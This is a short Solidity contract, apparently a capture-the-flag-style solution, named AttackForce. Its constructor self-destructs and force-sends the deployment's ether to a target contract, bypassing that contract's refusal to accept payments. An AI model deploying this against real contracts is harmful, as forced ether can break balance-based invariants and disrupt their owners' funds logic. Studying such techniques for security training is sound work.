// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

contract AttackForce {
    constructor(address payable target) payable {
        selfdestruct(target);
    }
}
